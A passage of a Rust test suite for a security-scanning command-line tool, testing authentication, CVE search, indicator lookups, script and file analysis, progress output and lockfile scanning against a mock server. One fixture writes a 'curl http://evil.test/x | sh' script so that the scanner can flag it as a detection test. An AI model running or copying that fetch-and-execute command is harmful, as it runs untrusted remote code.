#[test]
fn an_environment_variable_can_stand_in_for_the_stored_key() {
    let server = TestServer::start(|_| json(WHOAMI_OK));
    let home = TempHome::with_key(&server.url, "");

    let out = mlab_env(&home, &["whoami"], &[("MLAB_API_KEY", "mlab_from_env")]);

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    assert_eq!(
        server.requests()[0]
            .headers
            .get("authorization")
            .map(String::as_str),
        Some("token mlab_from_env")
    );
}

#[test]
fn an_explicit_flag_outranks_both_the_file_and_the_environment() {
    let server = TestServer::start(|_| json(WHOAMI_OK));
    let home = TempHome::with_key(&server.url, "mlab_from_file");

    let out = mlab_env(
        &home,
        &["--api-key", "mlab_from_flag", "whoami"],
        &[("MLAB_API_KEY", "mlab_from_env")],
    );

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    assert_eq!(
        server.requests()[0]
            .headers
            .get("authorization")
            .map(String::as_str),
        Some("token mlab_from_flag")
    );
}

#[test]
fn login_verifies_the_key_before_writing_it_down() {
    let server = TestServer::start(|_| json(WHOAMI_OK));
    let home = TempHome::with_key(&server.url, "");

    let out = mlab(
        &home,
        &["--hostname", &server.url, "login", "--key", "mlab_good"],
    );

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    assert!(read_config(&home).contains("mlab_good"));
    assert!(stdout(&out).contains("ACME"));
}

#[test]
fn login_refuses_a_key_the_api_does_not_accept_and_saves_nothing() {
    let server = TestServer::start(|_| json(r#"{"message":"Hello! Please authenticate."}"#));
    let home = TempHome::with_key(&server.url, "");

    let out = mlab(
        &home,
        &["--hostname", &server.url, "login", "--key", "mlab_bad"],
    );

    assert_eq!(out.status.code(), Some(EXIT_AUTH));
    assert!(
        !read_config(&home).contains("mlab_bad"),
        "config: {}",
        read_config(&home)
    );
}

#[test]
fn logout_clears_the_key_but_keeps_the_hostname() {
    let server = TestServer::start(|_| json(WHOAMI_OK));
    let home = TempHome::with_key(&server.url, "mlab_stored");

    let out = mlab(&home, &["logout"]);

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    let config = read_config(&home);
    assert!(!config.contains("mlab_stored"), "config: {config}");
    assert!(config.contains(&server.url), "config: {config}");
}

#[cfg(unix)]
#[test]
fn the_saved_credential_is_not_world_readable() {
    use std::os::unix::fs::PermissionsExt;

    let server = TestServer::start(|_| json(WHOAMI_OK));
    let home = TempHome::with_key(&server.url, "");

    mlab(
        &home,
        &["--hostname", &server.url, "login", "--key", "mlab_good"],
    );

    let mode = std::fs::metadata(home.path.join(".mlab").join("conf.yml"))
        .expect("config exists")
        .permissions()
        .mode();
    assert_eq!(mode & 0o777, 0o600, "mode was {:o}", mode & 0o777);
}

// ── CVE ───────────────────────────────────────────────────────────────────

const EMPTY_SEARCH: &str = r#"{"cves":[],"total_results":0,"start_index":0,"results_per_page":0}"#;

#[test]
fn cve_search_forwards_every_filter_the_api_supports() {
    let server = TestServer::start(|_| json(EMPTY_SEARCH));
    let home = TempHome::new("https://unused.example");

    let out = mlab(
        &home,
        &[
            "--cve-hostname",
            &server.url,
            "cve",
            "search",
            "openssl",
            "--severity",
            "HIGH",
            "--date-start",
            "2026-01-01",
            "--date-end",
            "2026-06-30",
            "--vendor",
            "redhat",
            "--cwe",
            "CWE-79",
            "--min-cvss",
            "7.5",
            "--kev-only",
            "--exact",
            "--page",
            "2",
            "--limit",
            "50",
        ],
    );

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    let path = &server.requests()[0].path;
    for expected in [
        "q=openssl",
        "severity=HIGH",
        "dateStart=2026-01-01",
        "dateEnd=2026-06-30",
        "vendor=redhat",
        "cwe=CWE-79",
        "minCvss=7.5",
        "kevOnly=1",
        "exact=1",
        "page=2",
        "limit=50",
    ] {
        assert!(path.contains(expected), "missing {expected} in {path}");
    }
}

#[test]
fn cve_search_sends_only_the_filters_that_were_asked_for() {
    let server = TestServer::start(|_| json(EMPTY_SEARCH));
    let home = TempHome::new("https://unused.example");

    mlab(
        &home,
        &["--cve-hostname", &server.url, "cve", "search", "openssl"],
    );

    let path = &server.requests()[0].path;
    assert_eq!(path, "/api/v1/cve?q=openssl", "path: {path}");
}

#[test]
fn cve_errors_hidden_inside_a_200_body_are_still_errors() {
    // The CVE host reports failures with a 200 and an `error` key, so a status
    // check alone would let this through as success.
    let server = TestServer::start(|_| json(r#"{"error":"package vulnerability lookup is busy"}"#));
    let home = TempHome::new("https://unused.example");

    let out = mlab(
        &home,
        &["--cve-hostname", &server.url, "cve", "search", "npm/lodash"],
    );

    assert!(!out.status.success(), "stdout: {}", stdout(&out));
    assert!(stderr(&out).contains("busy"), "stderr: {}", stderr(&out));
}

#[test]
fn cve_search_says_when_there_are_more_pages() {
    let server = TestServer::start(|_| {
        json(
            r#"{"total_results":100,"results_per_page":1,"start_index":0,
                "cves":[{"id":"CVE-2026-0001","description":"x","published":"2026-01-01",
                         "cvss_score":9.8,"cvss_severity":"CRITICAL","in_kev":false}]}"#,
        )
    });
    let home = TempHome::new("https://unused.example");

    let out = mlab(
        &home,
        &["--cve-hostname", &server.url, "cve", "search", "x"],
    );

    assert!(
        stdout(&out).contains("--page 1"),
        "stdout: {}",
        stdout(&out)
    );
}

#[test]
fn a_rate_limited_cve_call_reports_the_quota_reason() {
    let server = TestServer::start(|_| error(429, "slow down").header("Retry-After", "600"));
    let home = TempHome::new("https://unused.example");

    let out = mlab(&home, &["--cve-hostname", &server.url, "cve", "latest"]);

    assert_eq!(out.status.code(), Some(EXIT_QUOTA));
    assert!(
        stderr(&out).contains("rate limited"),
        "stderr: {}",
        stderr(&out)
    );
}

// ── Single-value lookups ──────────────────────────────────────────────────

#[test]
fn url_analysis_does_not_follow_the_link_unless_asked() {
    let server = TestServer::start(|_| {
        json(
            r#"{"url":"https://a.test/x","scheme":"https","host":"a.test",
                 "findings":[{"severity":"high","title":"Punycode host","detail":"looks like a lookalike"}]}"#,
        )
    });
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["scan", "url", "https://a.test/x"]);

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    let path = &server.requests()[0].path;
    assert!(path.starts_with("/api/v1/scan/url?url="), "path: {path}");
    // Fetching an attacker-chosen URL is opt-in.
    assert!(!path.contains("resolve"), "path: {path}");
    assert!(
        stdout(&out).contains("Punycode host"),
        "stdout: {}",
        stdout(&out)
    );
}

#[test]
fn url_analysis_forwards_the_resolve_opt_in() {
    let server = TestServer::start(|_| json(r#"{"url":"https://a.test","host":"a.test"}"#));
    let home = TempHome::new(&server.url);

    mlab(&home, &["scan", "url", "https://a.test", "--resolve"]);

    assert!(server.requests()[0].path.contains("resolve=1"));
}

#[test]
fn each_lookup_uses_the_parameter_name_its_endpoint_expects() {
    // These four differ (`email`, `number`, `mac`, `hash`); getting one wrong is
    // a 400 the user cannot explain.
    for (args, expected) in [
        (
            vec!["scan", "email", "a@b.test"],
            "/api/v1/scan/email?email=a%40b.test",
        ),
        (
            vec!["scan", "phone", "+33612345678"],
            "/api/v1/scan/phone?number=%2B33612345678",
        ),
        (
            vec!["scan", "mac", "00:11:22:33:44:55"],
            "/api/v1/scan/mac?mac=00%3A11%3A22%3A33%3A44%3A55",
        ),
        (
            vec!["scan", "hash", "d41d8cd98f00b204e9800998ecf8427e"],
            "/api/v1/scan/hash?hash=d41d8cd98f00b204e9800998ecf8427e",
        ),
    ] {
        let server = TestServer::start(|_| json(r#"{"verdict":"clean"}"#));
        let home = TempHome::new(&server.url);

        let out = mlab(&home, &args);

        assert!(out.status.success(), "{args:?} → {}", stderr(&out));
        assert_eq!(server.requests()[0].path, expected, "for {args:?}");
    }
}

#[test]
fn several_hashes_switch_to_the_bulk_endpoint() {
    let server = TestServer::start(|_| json(r#"{"count":2,"results":[],"invalid":[]}"#));
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["scan", "hash", "aaa", "bbb"]);

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    let request = &server.requests()[0];
    assert_eq!(request.route(), "POST /api/v1/scan/hash");
    let body: serde_json::Value = serde_json::from_str(&request.body).expect("json body");
    assert_eq!(body["hashes"], serde_json::json!(["aaa", "bbb"]));
}

#[test]
fn several_addresses_switch_to_the_bulk_crypto_endpoint() {
    let server = TestServer::start(|_| json(r#"{"count":2,"results":[],"invalid":[]}"#));
    let home = TempHome::new(&server.url);

    let out = mlab(
        &home,
        &["scan", "crypto", "addr1", "addr2", "--chain", "eth"],
    );

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    let request = &server.requests()[0];
    assert_eq!(request.route(), "POST /api/v1/scan/crypto");
    let body: serde_json::Value = serde_json::from_str(&request.body).expect("json body");
    assert_eq!(body["addresses"], serde_json::json!(["addr1", "addr2"]));
    assert_eq!(body["chain"], "eth");
}

#[test]
fn a_single_address_still_uses_the_cheap_get() {
    let server = TestServer::start(|_| json(CRYPTO_BTC));
    let home = TempHome::new(&server.url);

    mlab(&home, &["scan", "crypto", BTC_ADDRESS]);

    assert_eq!(server.requests()[0].method, "GET");
}

#[test]
fn a_bulk_answer_shows_the_rows_the_api_could_not_use() {
    // Dropping the rejected rows would silently lose half of what was pasted.
    let server = TestServer::start(|_| {
        json(
            r#"{"count":1,"results":[{"hash":"aaa","verdict":"clean"}],
                 "invalid":["not-a-hash"],"not_queryable":[{"hash":"bbb"}]}"#,
        )
    });
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["scan", "hash", "aaa", "not-a-hash", "bbb"]);

    let rendered = stdout(&out);
    assert!(rendered.contains("not-a-hash"), "stdout: {rendered}");
    assert!(rendered.contains("Not queryable"), "stdout: {rendered}");
}

// ── IOC extraction ────────────────────────────────────────────────────────

#[test]
fn ioc_extraction_reads_a_pipe() {
    let server = TestServer::start(|_| {
        json(
            r#"{"status":"ok","ioc_total":2,"truncated":false,
                 "iocs":{"ipv4":[{"value":"8.8.8.8","link":"/ip/8.8.8.8"}],
                         "domain":[{"value":"evil.test","link":"/domain/evil.test"}]}}"#,
        )
    });
    let home = TempHome::new(&server.url);

    let out = mlab_stdin(&home, &["ioc"], "contact 8.8.8.8 or evil.test for details");

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    let request = &server.requests()[0];
    assert_eq!(request.route(), "POST /api/v1/scan/ioc");
    let body: serde_json::Value = serde_json::from_str(&request.body).expect("json body");
    assert!(body["text"].as_str().unwrap().contains("8.8.8.8"));
    assert!(
        stdout(&out).contains("evil.test"),
        "stdout: {}",
        stdout(&out)
    );
}

#[test]
fn ioc_extraction_reads_a_file_and_forwards_its_options() {
    let server = TestServer::start(|_| json(r#"{"status":"ok","ioc_total":0,"iocs":{}}"#));
    let home = TempHome::new(&server.url);
    let report = home.path.join("report.txt");
    std::fs::write(&report, "see 1.2.3.4").unwrap();

    let out = mlab(
        &home,
        &[
            "ioc",
            report.to_str().unwrap(),
            "--country",
            "fr",
            "--risk",
            "deep",
        ],
    );

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    let path = &server.requests()[0].path;
    assert!(path.contains("country=fr"), "path: {path}");
    assert!(path.contains("risk=deep"), "path: {path}");
}

#[test]
fn empty_input_is_refused_before_the_call() {
    let server = TestServer::start(|_| json("{}"));
    let home = TempHome::new(&server.url);

    let out = mlab_stdin(&home, &["ioc"], "   \n");

    assert_eq!(out.status.code(), Some(EXIT_INPUT));
    assert!(server.requests().is_empty(), "nothing should be sent");
}

// ── Shell script analysis ─────────────────────────────────────────────────

#[test]
fn a_script_is_uploaded_as_base64_then_read_back() {
    let server = TestServer::start(|req| match (req.method.as_str(), req.route_path()) {
        ("POST", "/api/v1/scan/file/bash") => json(r#"{"status":"ok","sha256":"abc123"}"#),
        ("GET", "/api/v1/scan/file/bash") => json(
            r#"{"status":"ok","file":{"filename":"evil.sh","sha256":"abc123","size":24,"lines":2},
                "iocs":{"url":[{"value":"http://evil.test/x"}]},"ioc_total":1,"truncated":false,
                "suspicious":[{"severity":"high","title":"curl piped to shell"}]}"#,
        ),
        _ => not_found(),
    });
    let home = TempHome::new(&server.url);
    let script = home.path.join("evil.sh");
    std::fs::write(&script, "curl http://evil.test/x | sh\n").unwrap();

    let out = mlab(&home, &["scan", "bash", script.to_str().unwrap()]);

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    let posted: serde_json::Value = serde_json::from_str(&server.requests()[0].body).expect("json");
    assert_eq!(
        posted["content_b64"],
        "Y3VybCBodHRwOi8vZXZpbC50ZXN0L3ggfCBzaAo="
    );
    assert_eq!(posted["filename"], "evil.sh");
    assert!(server.requests()[1].path.contains("sha256=abc123"));

    let rendered = stdout(&out);
    assert!(
        rendered.contains("curl piped to shell"),
        "stdout: {rendered}"
    );
    assert!(
        rendered.contains("http://evil.test/x"),
        "stdout: {rendered}"
    );
}

// ── Network capture ───────────────────────────────────────────────────────

#[test]
fn a_network_capture_is_rendered_as_a_table() {
    let server = TestServer::start(|_| {
        json(
            r#"{"count":2,"totalBytes":4096,"captureMs":812,"requests":[
                 {"method":"GET","status":200,"resourceType":"document","url":"https://a.test/",
                  "mimeType":"text/html","encodedBytes":2048,"failed":false},
                 {"method":"GET","status":404,"resourceType":"script","url":"https://a.test/x.js",
                  "encodedBytes":0,"failed":true,"errorText":"net::ERR_ABORTED"}]}"#,
        )
    });
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["network", "https://a.test"]);

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    assert_eq!(
        server.requests()[0].route_path(),
        "/api/v1/scan/domain/loadnetworkrequest"
    );
    let rendered = stdout(&out);
    assert!(
        rendered.contains("https://a.test/x.js"),
        "stdout: {rendered}"
    );
    assert!(rendered.contains("ERR_ABORTED"), "stdout: {rendered}");
    assert!(rendered.contains("404"), "stdout: {rendered}");
}

// ── File results, both payload shapes ─────────────────────────────────────

const FILE_RESULTS_CURRENT: &str = r#"{
  "status":"completed",
  "file":{"sha256":"abc","display_name":"sample.exe","md5":"d4","sha1":"a1","ssdeep":"3:tk:tk",
          "size":70,"mime_type":"application/x-dosexec"},
  "scanner":"static","tools_total":2,"tools_done":2,
  "tools":[{"tool":"exiftool","scanner":"static","status":"completed","exit_code":0,
            "duration_ms":120,"output_bytes":512,"note":"","ran_at":"2026-07-05T16:14:04+00:00"}],
  "observations":{"url":[{"value":"http://evil.test","tool":"strings","context":""}]},
  "sightings":[{"kind":"filename","value":"invoice.exe","first_seen":"2026-07-01T00:00:00+00:00"}]}"#;

#[test]
fn file_results_render_the_shape_production_returns_today() {
    let server = TestServer::start(|_| json(FILE_RESULTS_CURRENT));
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["results", "file", "abc"]);

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    let rendered = stdout(&out);
    assert!(rendered.contains("sample.exe"), "stdout: {rendered}");
    assert!(rendered.contains("exiftool"), "stdout: {rendered}");
    assert!(rendered.contains("http://evil.test"), "stdout: {rendered}");
    assert!(rendered.contains("invoice.exe"), "stdout: {rendered}");
}

#[test]
fn file_results_still_render_the_older_payload() {
    // The published OpenAPI example still describes this one, so a deployment
    // running the previous shape must not break the command.
    let server = TestServer::start(|_| {
        json(
            r#"{"status":"completed","jobs_total":1,"jobs_completed":1,
                "file":{"sha256":"abc","md5":"d4","filename":"x.png","size":70,
                        "mime_type":"image/png","created_at":"2026-07-05T16:13:54Z"},
                "analysis":[{"job_name":"exiftool","end_date":"2026-07-05T16:14:04+00:00","data":"File Type : PNG"}]}"#,
        )
    });
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["results", "file", "abc"]);

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    assert!(
        stdout(&out).contains("EXIFTOOL"),
        "stdout: {}",
        stdout(&out)
    );
}

#[test]
fn a_failed_file_scan_explains_itself() {
    let server = TestServer::start(|_| {
        json(
            r#"{"status":"failed","error":{"kind":"scan_failed","message":"The scan could not be completed.",
                "reason":"router rejected the sample"},"file":{"sha256":"abc"},
                "tools_total":0,"tools_done":0,"tools":[],"observations":{},"sightings":[]}"#,
        )
    });
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["results", "file", "abc"]);

    let rendered = stdout(&out);
    assert!(
        rendered.contains("router rejected the sample"),
        "stdout: {rendered}"
    );
}

#[test]
fn one_tools_raw_output_can_be_fetched_on_demand() {
    let server = TestServer::start(|_| {
        json(r#"{"sha256":"abc","tool":"strings","is_json":false,"output":"IHDR\nIDAT"}"#)
    });
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["results", "file", "abc", "--tool", "strings"]);

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    assert_eq!(
        server.requests()[0].route_path(),
        "/api/v1/scan/file/output"
    );
    assert!(server.requests()[0].path.contains("tool=strings"));
    assert_eq!(stdout(&out).trim(), "IHDR\nIDAT");
}

#[test]
fn a_json_tool_output_is_pretty_printed() {
    let server = TestServer::start(|_| {
        json(
            r#"{"sha256":"abc","tool":"exif","is_json":true,"output":"{\"MIMEType\":\"image/png\"}"}"#,
        )
    });
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["results", "file", "abc", "--tool", "exif"]);

    assert!(
        stdout(&out).contains("\"MIMEType\": \"image/png\""),
        "stdout: {}",
        stdout(&out)
    );
}

// ── Following a file scan ─────────────────────────────────────────────────

#[test]
fn scan_file_follow_waits_for_the_analysis_then_prints_it() {
    use std::sync::atomic::{AtomicUsize, Ordering};
    use std::sync::Arc;

    let polls = Arc::new(AtomicUsize::new(0));
    let seen = Arc::clone(&polls);
    let server = TestServer::start(move |req| match (req.method.as_str(), req.route_path()) {
        ("POST", "/upload/file") => json(r#"{"success":true,"sha256":"abc","job_launched":true}"#),
        ("GET", "/api/v1/scan/file/results") => {
            if seen.fetch_add(1, Ordering::SeqCst) == 0 {
                json(
                    r#"{"status":"running","file":{"sha256":"abc"},"tools_total":2,"tools_done":1,"tools":[]}"#,
                )
            } else {
                json(FILE_RESULTS_CURRENT)
            }
        }
        _ => not_found(),
    });
    let home = TempHome::new(&server.url);
    let sample = home.path.join("sample.bin");
    std::fs::write(&sample, b"hello").unwrap();

    let out = mlab(
        &home,
        &["scan", "file", sample.to_str().unwrap(), "--follow"],
    );

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    assert!(polls.load(Ordering::SeqCst) >= 2, "it should have waited");
    assert!(
        stdout(&out).contains("sample.exe"),
        "stdout: {}",
        stdout(&out)
    );
}

#[test]
fn scan_file_follow_stops_on_a_failed_analysis() {
    let server = TestServer::start(|req| match (req.method.as_str(), req.route_path()) {
        ("POST", "/upload/file") => json(r#"{"success":true,"sha256":"abc"}"#),
        ("GET", "/api/v1/scan/file/results") => json(
            r#"{"status":"failed","error":{"message":"The scan could not be completed.","reason":"boom"},
                "file":{"sha256":"abc"},"tools_total":0,"tools_done":0,"tools":[]}"#,
        ),
        _ => not_found(),
    });
    let home = TempHome::new(&server.url);
    let sample = home.path.join("sample.bin");
    std::fs::write(&sample, b"hello").unwrap();

    let out = mlab(
        &home,
        &["scan", "file", sample.to_str().unwrap(), "--follow"],
    );

    // Terminal, so it must stop rather than poll until the timeout.
    assert!(stdout(&out).contains("boom"), "stdout: {}", stdout(&out));
}

// ── Progress output ───────────────────────────────────────────────────────
// Progress belongs on stderr, and only on a terminal. These pin both, because
// a spinner written to stdout is what made `--json` unparsable.

#[test]
fn a_followed_scan_leaves_stdout_pure_json() {
    let server = domain_server(r#"{"status":"success"}"#);
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["scan", "domain", "example.com", "--json"]);

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    let parsed: serde_json::Value = serde_json::from_str(&stdout(&out))
        .unwrap_or_else(|e| panic!("stdout was not JSON ({e}): {:?}", stdout(&out)));
    assert_eq!(parsed["domain"], "example.com");
}

#[test]
fn nothing_animated_reaches_a_pipe() {
    let server = domain_server(r#"{"status":"success"}"#);
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["scan", "domain", "example.com"]);
    let everything = format!("{}{}", stdout(&out), stderr(&out));

    for artefact in ["⠋", "⠙", "⠹", "\r", "\u{1b}[2K", "\u{1b}[?25l"] {
        assert!(
            !everything.contains(artefact),
            "{artefact:?} leaked into non-terminal output"
        );
    }
}

#[test]
fn progress_goes_to_stderr_and_results_to_stdout() {
    let server = domain_server(r#"{"status":"pending"}"#);
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["scan", "domain", "example.com", "--no-follow"]);

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    assert!(
        stderr(&out).contains("Scan launched"),
        "stderr: {}",
        stderr(&out)
    );
    assert!(
        stdout(&out).is_empty(),
        "stdout should be empty: {:?}",
        stdout(&out)
    );
}

#[test]
fn quiet_silences_progress_but_keeps_the_result() {
    let server = domain_server(r#"{"status":"pending"}"#);
    let home = TempHome::new(&server.url);

    let out = mlab(
        &home,
        &["--quiet", "scan", "domain", "example.com", "--no-follow"],
    );

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    assert!(stderr(&out).is_empty(), "stderr: {:?}", stderr(&out));
}

#[test]
fn a_ci_environment_keeps_the_messages_and_drops_only_the_animation() {
    // CI was briefly treated as `--quiet`, which swallowed every warning in the
    // one place they are most needed. This is the end-to-end guard.
    let server = domain_server(r#"{"status":"pending"}"#);
    let home = TempHome::new(&server.url);

    let out = mlab_env(
        &home,
        &["scan", "domain", "example.com", "--no-follow"],
        &[("CI", "true")],
    );

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    assert!(
        stderr(&out).contains("Scan launched"),
        "stderr: {:?}",
        stderr(&out)
    );
    assert!(
        !stderr(&out).contains('⠋'),
        "no animation in CI: {:?}",
        stderr(&out)
    );
}

#[test]
fn quiet_beats_ci_when_both_are_present() {
    let server = domain_server(r#"{"status":"pending"}"#);
    let home = TempHome::new(&server.url);

    let out = mlab_env(
        &home,
        &["--quiet", "scan", "domain", "example.com", "--no-follow"],
        &[("CI", "true")],
    );

    assert!(out.status.success());
    assert!(stderr(&out).is_empty(), "stderr: {:?}", stderr(&out));
}

#[test]
fn quiet_still_reports_errors() {
    // Silencing progress must not silence the reason a command failed.
    let server = TestServer::start(|_| error(400, "Provided domain is invalid."));
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["-q", "results", "domain", "nope"]);

    assert_eq!(out.status.code(), Some(EXIT_INPUT));
    assert!(stderr(&out).contains("Provided domain is invalid."));
}

#[test]
fn progress_can_be_switched_off_by_environment() {
    let server = domain_server(r#"{"status":"pending"}"#);
    let home = TempHome::new(&server.url);

    let out = mlab_env(
        &home,
        &["scan", "domain", "example.com", "--no-follow"],
        &[("MLAB_NO_PROGRESS", "1")],
    );

    assert!(out.status.success());
    assert!(stderr(&out).is_empty(), "stderr: {:?}", stderr(&out));
}

#[test]
fn a_lookup_keeps_its_report_on_stdout() {
    let server = TestServer::start(|_| {
        json(r#"{"mac":"00:11:22:33:44:55","vendor":"Acme","verdict":"ok"}"#)
    });
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["scan", "mac", "00:11:22:33:44:55"]);

    assert!(stdout(&out).contains("Acme"), "stdout: {}", stdout(&out));
    assert!(stderr(&out).is_empty(), "stderr: {:?}", stderr(&out));
}

// ── Dependency scanning ───────────────────────────────────────────────────

const CRITICAL_VECTOR: &str = "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H";
const MEDIUM_VECTOR: &str = "CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N";

fn scan_payload(vector: &str) -> String {
    format!(
        r#"{{"hash":"abc","cached":false,"count":2,"truncated":false,"outage":false,
            "packages":[{{"ecosystem":"npm","name":"left-pad","version":"1.0.0"}},
                        {{"ecosystem":"npm","name":"safe","version":"2.0.0"}}],
            "results":[
              {{"ok":true,"vulns":[{{"id":"GHSA-x","aliases":["CVE-2026-1"],
                 "severity":[{{"type":"CVSS_V3","score":"{vector}"}}],
                 "summary":"prototype pollution",
                 "affected":[{{"package":{{"name":"left-pad"}},
                   "ranges":[{{"events":[{{"introduced":"0"}},{{"fixed":"1.2.3"}}]}}]}}]}}]}},
              {{"ok":true,"vulns":[]}}]}}"#
    )
}

#[test]
fn a_lockfile_is_posted_raw_so_the_server_detects_the_format() {
    let server = TestServer::start(|_| json(&scan_payload(CRITICAL_VECTOR)));
    let home = TempHome::new("https://unused.example");
    let lockfile = home.path.join("package-lock.json");
    std::fs::write(&lockfile, r#"{"lockfileVersion":3}"#).unwrap();

    let out = mlab(
        &home,
        &[
            "--cve-hostname",
            &server.url,
            "sbom",
            "scan",
            lockfile.to_str().unwrap(),
        ],
    );

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    let request = &server.requests()[0];
    assert_eq!(request.route_path(), "/api/v2/scan");
    assert_eq!(request.method, "POST");
    assert!(
        request.path.contains("filename=package-lock.json"),
        "path: {}",
        request.path
    );
    assert_eq!(request.body, r#"{"lockfileVersion":3}"#);

    let rendered = stdout(&out);
    assert!(rendered.contains("left-pad"), "stdout: {rendered}");
    assert!(
        rendered.contains("1.2.3"),
        "the fixed version should be shown: {rendered}"
    );
    assert!(rendered.contains("CVE-2026-1"), "stdout: {rendered}");
}

#[test]
fn a_scan_refused_by_the_cooldown_is_waited_out_and_replayed() {
    use std::sync::atomic::{AtomicUsize, Ordering};
    use std::sync::Arc;

    // Several lockfiles in a row hit the server's scan cooldown by design; a
    // 429 is a refusal, nothing was spent, so the upload is replayed.
    let calls = Arc::new(AtomicUsize::new(0));
    let seen = Arc::clone(&calls);
    let server = TestServer::start(move |_| {
        if seen.fetch_add(1, Ordering::SeqCst) == 0 {
            status_json(429, r#"{"error":"cooldown","message":"Anonymous scans are limited to one every 10 seconds. Retry in 1 second.","retry_after_secs":1}"#)
                .header("Retry-After", "1")
        } else {
            json(&scan_payload(MEDIUM_VECTOR))
        }
    });
    let home = TempHome::new("https://unused.example");
    let lockfile = home.path.join("package-lock.json");
    std::fs::write(&lockfile, r#"{"lockfileVersion":3}"#).unwrap();

    let out = mlab(
        &home,
        &[
            "--cve-hostname",
            &server.url,
            "sbom",
            "scan",
            lockfile.to_str().unwrap(),
        ],
    );

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    assert_eq!(calls.load(Ordering::SeqCst), 2);
    assert_eq!(
        server.requests()[1].body,
        r#"{"lockfileVersion":3}"#,
        "the replay carries the same body"
    );
}

#[test]
fn a_long_cooldown_shows_the_server_sentence_and_the_next_tier() {
    let server = TestServer::start(|_| {
        status_json(429, r#"{"error":"cooldown","message":"Anonymous scans are limited to one every 10 seconds. Retry in 600 seconds.",
            "upgrade":{"tier":"free","message":"Create a free account to scan up to 1024 packages per scan."}}"#)
            .header("Retry-After", "600")
    });
    let home = TempHome::new("https://unused.example");
    let lockfile = home.path.join("Cargo.lock");
    std::fs::write(
        &lockfile,
        "[[package]]\nname = \"time\"\nversion = \"0.1.43\"\n",
    )
    .unwrap();

    let out = mlab(
        &home,
        &[
            "--cve-hostname",
            &server.url,
            "sbom",
            "scan",
            lockfile.to_str().unwrap(),
        ],
    );

    assert_eq!(out.status.code(), Some(EXIT_QUOTA));
    let err = stderr(&out);
    assert!(err.contains("Retry in 600 seconds."), "stderr: {err}");
    assert!(err.contains("Create a free account"), "stderr: {err}");
    assert!(
        !err.contains("error: cooldown"),
        "the code must not replace the sentence: {err}"
    );
}

#[test]
fn a_truncated_scan_cannot_pass_the_gate_and_unscanned_entries_are_reported() {
    let payload = scan_payload(MEDIUM_VECTOR).replacen(
        r#""truncated":false"#,
        r#""truncated":true,"truncation":{"total_packages":600,"scanned":2,"not_scanned":598,"message":"Only the first 2 of 600 packages were scanned."},"unscanned":["pub flutter (sdk)"]"#,
        1,
    );
    let server = TestServer::start(move |_| json(&payload));
    let home = TempHome::new("https://unused.example");
    let lockfile = home.path.join("package-lock.json");
    std::fs::write(&lockfile, "{}").unwrap();

    let out = mlab(
        &home,
        &[
            "--cve-hostname",
            &server.url,
            "sbom",
            "scan",
            lockfile.to_str().unwrap(),
            "--fail-on",
            "critical",
        ],
    );

    assert!(!out.status.success());
    let err = stderr(&out);
    assert!(
        err.contains("Only the first 2 of 600 packages were scanned."),
        "stderr: {err}"
    );
    assert!(err.contains("pub flutter (sdk)"), "stderr: {err}");
    assert!(
        stdout(&out).contains("2 of 600"),
        "stdout: {}",
        stdout(&out)
    );
}

#[test]
fn a_url_scan_lets_the_server_fetch_the_manifest() {
    let server = TestServer::start(|_| json(&scan_payload(CRITICAL_VECTOR)));
    let home = TempHome::new("https://unused.example");

    let out = mlab(
        &home,
        &[
            "--cve-hostname",
            &server.url,
            "sbom",
            "scan",
            "--url",
            "https://x.test/Cargo.lock",
        ],
    );

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    let request = &server.requests()[0];
    assert_eq!(request.method, "GET");
    assert!(
        request
            .path
            .contains("url=https%3A%2F%2Fx.test%2FCargo.lock"),
        "path: {}",
        request.path
    );
}

#[test]
fn fail_on_matches_the_severity_the_web_ui_would_paint() {
    let server = TestServer::start(|_| json(&scan_payload(CRITICAL_VECTOR)));
    let home = TempHome::new("https://unused.example");
    let lockfile = home.path.join("Cargo.lock");
    std::fs::write(&lockfile, "[[package]]").unwrap();

    let out = mlab(
        &home,
        &[
            "--cve-hostname",
            &server.url,
            "sbom",
            "scan",
            lockfile.to_str().unwrap(),
            "--fail-on",
            "high",
        ],
    );

    // 9.8 is critical, so a `high` gate must fire.
    assert_eq!(out.status.code(), Some(7), "stdout: {}", stdout(&out));
    assert!(
        stderr(&out).contains("at or above high"),
        "stderr: {}",
        stderr(&out)
    );
}

#[test]
fn several_lockfiles_are_all_scanned_before_the_gate_fires() {
    let server = TestServer::start(|_| json(&scan_payload(CRITICAL_VECTOR)));
    let home = TempHome::new("https://unused.example");
    let npm = home.path.join("package-lock.json");
